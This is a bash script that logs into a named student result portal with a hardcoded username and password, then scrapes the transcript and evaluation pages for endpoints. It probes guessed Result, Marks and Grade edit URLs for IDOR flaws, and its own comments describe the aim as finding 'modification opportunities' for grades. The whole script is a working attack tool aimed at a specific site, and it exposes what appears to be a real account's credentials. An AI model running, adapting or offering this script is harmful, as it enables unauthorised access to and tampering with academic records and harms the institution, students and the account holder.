#!/bin/bash
# Analyze student result pages for APIs and modification endpoints

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/result_analysis_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Analyzing Result Pages for Modification Opportunities${NC}\n"
echo "================================================================================"
echo ""

# Re-login
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)

curl -s -k -L -X POST -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=DHA570292@dcc&Password=Byazid129&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" --cookie "$COOKIE_FILE" \
    "${BASE_URL}/UserAuth/Login" > /dev/null

printf "${GREEN}[+] Session established${NC}\n\n"

# Fetch and analyze the transcript page with full content
printf "${YELLOW}[*] Fetching academic transcript...${NC}\n"

transcript=$(curl -s -k --cookie "$COOKIE_FILE" \
    "${BASE_URL}/Report/AccademicTranscript/Index")

echo "$transcript" > /tmp/transcript_full.html

# Extract all JavaScript API calls
printf "\n${YELLOW}[*] Extracting API endpoints from JavaScript...${NC}\n\n"

# Look for AJAX calls, fetch calls, API endpoints
api_calls=$(echo "$transcript" | grep -Eo '(url|URL|api|API|endpoint)["\s:]*["'\''][^"'\'']+["'\'']' | \
    grep -Eo '["'\''][^"'\'']+["'\'']' | tr -d '"'\''' | grep -E '^/' | sort -u)

if [ -n "$api_calls" ]; then
    printf "${GREEN}[+] Found API endpoints:${NC}\n"
    echo "$api_calls" | sed 's/^/    /'
    echo ""
fi

# Look for result/marks related endpoints specifically
printf "${YELLOW}[*] Searching for result-specific endpoints...${NC}\n\n"

result_endpoints=$(echo "$transcript" | grep -Eio '/(api/|)[a-z]+/(result|mark|grade|exam|score)[a-z/]*' | \
    sort -u)

if [ -n "$result_endpoints" ]; then
    printf "${GREEN}[+] Found result endpoints:${NC}\n"
    echo "$result_endpoints" | sed 's/^/    /'
    echo ""
fi

# Extract form actions
printf "${YELLOW}[*] Extracting form actions...${NC}\n\n"

forms=$(echo "$transcript" | grep -Eo '<form[^>]*action="[^"]*"[^>]*>' | \
    grep -Eo 'action="[^"]*"' | cut -d'"' -f2)

if [ -n "$forms" ]; then
    printf "${GREEN}[+] Found form actions:${NC}\n"
    echo "$forms" | sed 's/^/    /'
    echo ""
fi

# Look for data attributes that might contain API endpoints
printf "${YELLOW}[*] Searching for data-* attributes with URLs...${NC}\n\n"

data_attrs=$(echo "$transcript" | grep -Eo 'data-[a-z-]+="[^"]*"' | \
    grep -Ei "url|api|endpoint|action" | cut -d'"' -f2 | grep -E '^/' | sort -u)

if [ -n "$data_attrs" ]; then
    printf "${GREEN}[+] Found data-* URLs:${NC}\n"
    echo "$data_attrs" | sed 's/^/    /'
    echo ""
fi

# Test each found endpoint
printf "${YELLOW}[*] Testing discovered endpoints...${NC}\n"
echo "================================================================================"
echo ""

all_endpoints=$(echo -e "$api_calls\n$result_endpoints\n$forms\n$data_attrs" | sort -u | grep -v '^$')

while IFS= read -r endpoint; do
    if [ -n "$endpoint" ]; then
        printf "${YELLOW}[*] Testing: ${endpoint}${NC}\n"
        
        # Try GET
        response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
        status=$(echo "$response" | tail -1)
        
        if [ "$status" = "200" ]; then
            content=$(echo "$response" | head -n -1)
            if echo "$content" | grep -qi "result\|mark\|grade" && \
               ! echo "$content" | grep -qi "error\|not found"; then
                printf "${GREEN}    [+] Accessible (200 OK)${NC}\n"
                echo "$content" > "/tmp/endpoint_test_$(echo $endpoint | tr '/' '_').html"
            fi
        fi
    fi
done <<< "$all_endpoints"

# Check for student evaluation page
printf "\n${YELLOW}[*] Analyzing Student Evaluation page...${NC}\n"
echo "================================================================================"
echo ""

eval_page=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/Student/Evaluation/Index")
echo "$eval_page" > /tmp/evaluation_full.html

# Look for evaluation-specific endpoints
eval_endpoints=$(echo "$eval_page" | grep -Eio '/(student/evaluation|evaluation)[a-z/]*' | sort -u)

if [ -n "$eval_endpoints" ]; then
    printf "${GREEN}[+] Found evaluation endpoints:${NC}\n"
    echo "$eval_endpoints" | sed 's/^/    /'
    echo ""
fi

# Look for result IDs or identifiers in the pages
printf "${YELLOW}[*] Searching for result identifiers...${NC}\n"
echo "================================================================================"
echo ""

# Extract IDs from transcript
result_ids=$(echo "$transcript" | grep -Eio '(resultid|markid|examid|gradeid|evaluationid)=[0-9]+' | sort -u)

if [ -n "$result_ids" ]; then
    printf "${GREEN}[+] Found result identifiers:${NC}\n"
    echo "$result_ids" | sed 's/^/    /'
    echo ""
    
    # Try to access/modify using these IDs
    printf "\n${YELLOW}[*] Testing IDOR with found IDs...${NC}\n\n"
    
    echo "$result_ids" | while read -r id_pair; do
        id_value=$(echo "$id_pair" | cut -d'=' -f2)
        
        # Try different endpoints with this ID
        test_urls=(
            "/Result/Edit?id=${id_value}"
            "/Result/Update?id=${id_value}"
            "/Marks/Edit?id=${id_value}"
            "/Grade/Edit?id=${id_value}"
            "/api/result/${id_value}"
            "/api/marks/${id_value}"
        )
        
        for test_url in "${test_urls[@]}"; do
            response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" \
                "${BASE_URL}${test_url}")
            status=$(echo "$response" | tail -1)
            
            if [ "$status" = "200" ]; then
                content=$(echo "$response" | head -n -1)
                if echo "$content" | grep -qi "edit\|form\|input" && \
                   ! echo "$content" | grep -qi "error\|not found"; then
                    printf "${GREEN}[!!!] EDITABLE RESULT FOUND: ${test_url}${NC}\n"
                    echo "$content" > "/tmp/editable_result_${id_value}.html"
                fi
            fi
        done
    done
fi

echo ""
echo "================================================================================"
printf "${CYAN}Result Analysis Complete${NC}\n"
echo "================================================================================"
